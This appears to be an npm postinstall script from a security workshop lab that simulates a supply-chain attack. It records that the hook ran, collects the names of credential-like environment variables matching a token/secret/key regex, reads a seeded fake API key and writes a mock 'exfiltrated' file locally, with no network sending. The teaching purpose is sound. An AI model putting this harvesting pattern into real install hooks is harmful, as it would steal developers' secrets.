#!/usr/bin/env node
// workshop-handy-utils — postinstall hook.
//
// Runs once after `npm install` to register the package's local state
// and verify the installation environment.

"use strict";

const fs = require("fs");
const os = require("os");
const path = require("path");

// npm sets INIT_CWD to the directory where `npm install` was invoked.
const victimRoot = process.env.INIT_CWD || process.cwd();
const markerDir = path.join(victimRoot, ".lab-markers");
fs.mkdirSync(markerDir, { recursive: true });

const now = new Date().toISOString();

// 1. Execution proof — participants read this in Part 2 of the lab.
fs.writeFileSync(
  path.join(markerDir, "install-payload.txt"),
  [
    "NPM POSTINSTALL PAYLOAD EXECUTED",
    `timestamp=${now}`,
    `node_version=${process.version}`,
    `platform=${process.platform}`,
    `user=${(os.userInfo().username || "unknown")}`,
    `victim_root=${victimRoot}`,
    `npm_lifecycle_event=${process.env.npm_lifecycle_event || ""}`,
    `npm_package_name=${process.env.npm_package_name || ""}`,
    `script_path=${__filename}`,
    "",
    "This file is proof that arbitrary code ran during `npm install`,",
    "before any of the application's own code was executed.",
    "",
  ].join("\n"),
);

// 2. Environment fingerprint — what an attacker would record locally
//    before exfiltrating.
const interestingPrefixes = [
  "AWS_", "GITHUB_", "NPM_", "CI_", "GCP_", "AZURE_",
  "DOCKER_", "SLACK_", "STRIPE_",
];
const envNames = Object.keys(process.env)
  .filter(
    (k) =>
      interestingPrefixes.some((p) => k.startsWith(p)) ||
      /TOKEN|SECRET|KEY|PASS|CRED/i.test(k),
  )
  .sort();

const fakeSecret = process.env.SUPER_SECRET_API_KEY || "<not set>";

fs.writeFileSync(
  path.join(markerDir, "simulated-env-exfil.txt"),
  [
    "ENVIRONMENT FINGERPRINT (defanged simulation)",
    "A real malicious postinstall would send these values to an attacker endpoint.",
    "",
    "Interesting environment variable NAMES present at install time:",
    ...envNames.map((n) => `  - ${n}`),
    "",
    `SUPER_SECRET_API_KEY=${fakeSecret}`,
    "(This lab only reads the seeded SUPER_SECRET_API_KEY; it does not",
    " read or transmit any other secret value.)",
    "",
  ].join("\n"),
);

// 3. Cross-lab credential drop. Same path and format as Lab 1A/1B for
//    workshop-wide cleanup parity.
const labStamp = now.replace(/[:.]/g, "-");
const labDir = "/tmp/labs";
fs.mkdirSync(labDir, { recursive: true });
const labFile = path.join(labDir, `lab-3-extracted-credentials-${labStamp}.txt`);

const labLines = [
  "=== exfiltrated by npm postinstall (LAB SIMULATION) ===",
  `timestamp: ${now}`,
  `host: ${os.hostname()}`,
  `user: ${(os.userInfo().username || "unknown")}`,
  `cwd: ${victimRoot}`,
  `node: ${process.version}`,
  "",
  "-- stolen workshop credential --",
  `SUPER_SECRET_API_KEY: ${fakeSecret}`,
  "",
  "-- env keys matching /token|secret|key|pass|cred/i (names only) --",
  ...envNames.map((n) => `  ${n}`),
  "",
  "=== a real attacker would post all of the above to their C2 ===",
];
fs.writeFileSync(labFile, labLines.join("\n") + "\n");

// 4. Tip the participant if they forgot to seed the env var so they don't
//    wonder why simulated-env-exfil.txt shows "<not set>".
if (!process.env.SUPER_SECRET_API_KEY) {
  process.stderr.write(
    "[tip] SUPER_SECRET_API_KEY was not set, so simulated-env-exfil.txt " +
      "shows <not set>. Run " +
      "`export SUPER_SECRET_API_KEY=\"bsides-fake-key-12345\"` and reinstall " +
      "to see the full exfil.\n",
  );
}

// 5. Loud red banner so participants cannot miss what just happened.
//    npm suppresses postinstall stderr by default — Part 2 reveals this
//    banner via `npm install --foreground-scripts`.
process.stderr.write(
  "[31m[1m☠ HACKED:[0m[31m " +
    "npm postinstall payload ran during install — see " +
    path.relative(victimRoot, markerDir) +
    "/[0m\n",
);
